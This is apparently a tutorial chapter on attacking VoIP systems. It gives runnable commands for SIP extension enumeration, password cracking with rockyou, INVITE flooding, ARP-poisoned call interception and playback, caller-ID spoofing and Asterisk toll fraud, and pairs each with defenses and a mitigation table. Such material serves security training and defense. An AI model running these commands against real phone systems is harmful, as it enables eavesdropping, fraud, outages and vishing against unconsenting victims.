# 17.01 — VoIP Attacks

Voice over IP (VoIP) systems run on SIP (Session Initiation Protocol) and RTP (Real-time Transport Protocol). They are frequently overlooked in security audits despite being critical communication infrastructure.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | SIP signaling (REGISTER, INVITE, BYE, OPTIONS), SDP media negotiation |
| **L6 Presentation** | SRTP (encrypted media), codec negotiation |
| **L5 Session** | SIP dialog establishment and teardown |
| **L4 Transport** | UDP 5060 (SIP), TCP 5060/5061 (SIP-TLS), UDP 10000-20000 (RTP media) |
| **L3 Network** | IP routing for voice traffic |
| **L2 Data Link** | QoS DSCP marking for voice |
| **L1 Physical** | Physical IP phone connections |

---

## Logical Order

```
1. Discover SIP services and devices
2. Enumerate extensions (SIP users)
3. Crack SIP authentication
4. Intercept and record calls (if unencrypted RTP)
5. Test for toll fraud (make unauthorized calls)
6. Test for DoS (flood SIP server)
7. Vishing via spoofed caller ID
```

---

## Tools

### SIPVicious — VoIP Scanning Suite

```bash
# Install
sudo apt install sipvicious -y

# --- svmap: SIP server discovery ---
svmap 192.168.1.0/24
# Finds SIP devices: IP phones, PBX servers, Asterisk, FreePBX

# Specific port
svmap 192.168.1.0/24 -p 5060

# --- svwar: Extension (user) enumeration ---
# Try extensions 100-999
svwar -e100-999 192.168.1.10

# Common extension ranges
svwar -e100-199 192.168.1.10   # 3-digit
svwar -e1000-9999 192.168.1.10  # 4-digit

# Method to use for probing
svwar -e100-999 --method=REGISTER 192.168.1.10
svwar -e100-999 --method=OPTIONS 192.168.1.10

# --- svcrack: SIP password cracking ---
svcrack -u 100 192.168.1.10 -d /usr/share/wordlists/rockyou.txt
# -u: extension to crack

# Crack multiple users
for ext in 100 101 102 200; do
  svcrack -u $ext 192.168.1.10 -d /usr/share/wordlists/rockyou.txt
done

# --- svreport: generate report ---
svreport process -f xml -o /tmp/voip_report.xml

# --- svcrash: crash SIP devices (DoS) ---
# svcrash -i 192.168.1.10   # use with caution in lab only
```

**OSI Layer:** L7 (SIP), L4 (UDP 5060)  
**Weakness exposed:** SIP extension enumeration; weak PIN/password authentication; device fingerprinting  
**Defense:** Fail2ban for SIP; require strong SIP passwords; IP whitelist for SIP registrar; TLS

---

### Metasploit — SIP Modules

```bash
msfconsole

# SIP endpoint scanner
use auxiliary/scanner/sip/enumerator
set RHOSTS 192.168.1.0/24
run

# SIP options scanner
use auxiliary/scanner/sip/options
set RHOSTS 192.168.1.0/24
run

# SIP INVITE flood (DoS)
use auxiliary/dos/sip/invite_flood
set RHOSTS 192.168.1.10
set RPORT 5060
run
```

---

### Wireshark — VoIP Call Capture and Replay

```bash
# Capture on SIP/RTP ports
sudo wireshark -i eth0 -f "port 5060 or portrange 10000-20000"

# Inside Wireshark:
# Display filter for SIP: sip
# Display filter for RTP: rtp
# Follow a call: Telephony → VoIP Calls → select call → Play Streams

# Decode RTP audio:
# Telephony → RTP → Stream Analysis → Save Audio (WAV)
# → You can listen to the recorded call

# Save to PCAP then analyze
sudo tcpdump -i eth0 -w /tmp/voip_capture.pcap port 5060 or portrange 10000-20000

# Open in Wireshark
wireshark /tmp/voip_capture.pcap
# Telephony → VoIP Calls → Play audio
```

**OSI Layer:** L7 (SIP), L4 (RTP over UDP)  
**Weakness exposed:** Unencrypted calls captured and replayed as audio files  
**Defense:** SRTP for media encryption; SIP-TLS (port 5061); end-to-end ZRTP

---

### Viproy — VoIP Penetration Testing Framework

```bash
# Install (Metasploit module)
git clone https://github.com/fozavci/viproy-voipkit /opt/viproy
# Copy modules to Metasploit modules directory

msfconsole
use auxiliary/scanner/sip/viproy_sip_scan
set RHOSTS 192.168.1.0/24
run

# Caller ID spoofing test
use auxiliary/voip/viproy_sip_caller_id_spoof
set RHOSTS 192.168.1.10
set CALLERID "CEO-OFFICE"
set TO_EXT 200
run
```

---

### Asterisk CLI — Attack from Inside PBX

```bash
# If you gain access to an Asterisk PBX server
asterisk -r   # connect to running Asterisk CLI

# Inside Asterisk CLI:
core show channels          # active calls
sip show peers              # registered SIP peers
sip show registry           # outbound trunk registrations
sip show users              # local SIP users
database show               # AstDB (stored data including credentials)

# Toll fraud: originate a call through the PBX to an external number
channel originate SIP/trunk/+15551234567 application Playback demo-congrats
```

**Weakness exposed:** Full call control, toll fraud, intercept all calls on the PBX  
**Defense:** Strong AMI (Asterisk Manager Interface) password; firewall AMI; audit dialplan

---

## Hands-On Lab Scenario

**Target:** VulnVoIP lab or home Asterisk server

```bash
# Step 1 — Discover SIP services
svmap 192.168.1.0/24 -p 5060,5061

# Step 2 — Enumerate extensions
svwar -e100-999 192.168.1.10 --method=REGISTER

# Step 3 — Crack extension password
svcrack -u 101 192.168.1.10 -d /usr/share/wordlists/rockyou.txt

# Step 4 — Capture a call (via ARP poison first if needed)
sudo arpspoof -i eth0 -t 192.168.1.20 192.168.1.1 &
sudo wireshark -i eth0 -f "port 5060 or portrange 10000-20000" -w /tmp/voip.pcap

# Step 5 — Play back captured call
# Wireshark → Telephony → VoIP Calls → Play Streams
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| No SIP authentication | Unauthorized calls, extension enumeration | Require auth on all REGISTER/INVITE |
| Weak SIP PIN | Brute-force via svcrack | Strong passwords (not 4-digit PINs) |
| Unencrypted RTP | Call recording, eavesdropping | SRTP + ZRTP or SIP-TLS |
| Caller ID not validated | Vishing via spoofed caller ID | STIR/SHAKEN framework; don't trust caller ID alone |
| SIP exposed to internet | Toll fraud, DoS | IP whitelist; fail2ban; SBC (Session Border Controller) |
| AMI exposed with weak credentials | Full PBX control, all call recording | Strong AMI password; bind to localhost; firewall |
